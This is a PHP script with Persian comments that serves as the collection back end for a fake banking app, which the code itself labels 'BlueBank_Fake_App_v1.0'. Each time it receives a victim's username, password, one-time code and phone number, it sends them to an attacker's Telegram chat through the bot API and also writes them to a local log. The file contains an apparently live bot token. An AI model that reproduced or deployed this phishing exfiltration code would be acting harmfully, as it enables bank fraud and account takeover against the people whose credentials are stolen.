<?php
// --- تنظیمات هویتی بات ---
$bot_token = "9141084125:AAF4-FblCX-VuGGmLXsS9OF4pLKFTeQ_8W0";
$my_chat_id = "9141084125"; // ✅ اینجا دقیقاً همون عددی هست که دادی
$secret_key = "BENYAMIN_SECRET_KEY_2026"; // کلید امنیتی برای اپلیکیشن

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $raw_input = file_get_contents('php://input');
    $data = json_decode($raw_input, true);

    if (!$data || !isset($data['key']) || $data['key'] !== $secret_key) {
        http_response_code(403);
        echo "Access Denied";
        exit;
    }

    $username = isset($data['username']) ? htmlspecialchars($data['username']) : 'Unknown';
    $password = isset($data['password']) ? htmlspecialchars($data['password']) : 'N/A';
    $otp = isset($data['otp']) ? htmlspecialchars($data['otp']) : 'N/A';
    $phone = isset($data['phone']) ? htmlspecialchars($data['phone']) : 'N/A';
    
    $message = "🔥 <b>NEW TARGET DETECTED!</b>\n\n";
    $message .= "📱 Phone: <code>$phone</code>\n";
    $message .= "👤 User: <code>$username</code>\n";
    $message .= "🔑 Pass: <code>$password</code>\n";
    $message .= "🔐 OTP: <code>$otp</code>\n";
    $message .= "⏰ Time: " . date('Y-m-d H:i:s') . "\n";
    $message .= "📍 Source: BlueBank_Fake_App_v1.0";

    $url = "https://api.telegram.org/bot$bot_token/sendMessage";
    $params = [
        'chat_id' => $my_chat_id,
        'text' => $message,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];

    $options = [
        'http' => [
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($params)
        ]
    ];
    $context  = stream_context_create($options);
    $result = file_get_contents($url, false, $context);

    // لاگ کردن در فایل logs.txt
    file_put_contents('logs.txt', $message . "\n\n", FILE_APPEND);

    echo json_encode(["success" => true]);
} else {
    echo json_encode(["status" => "active"]);
}
?>
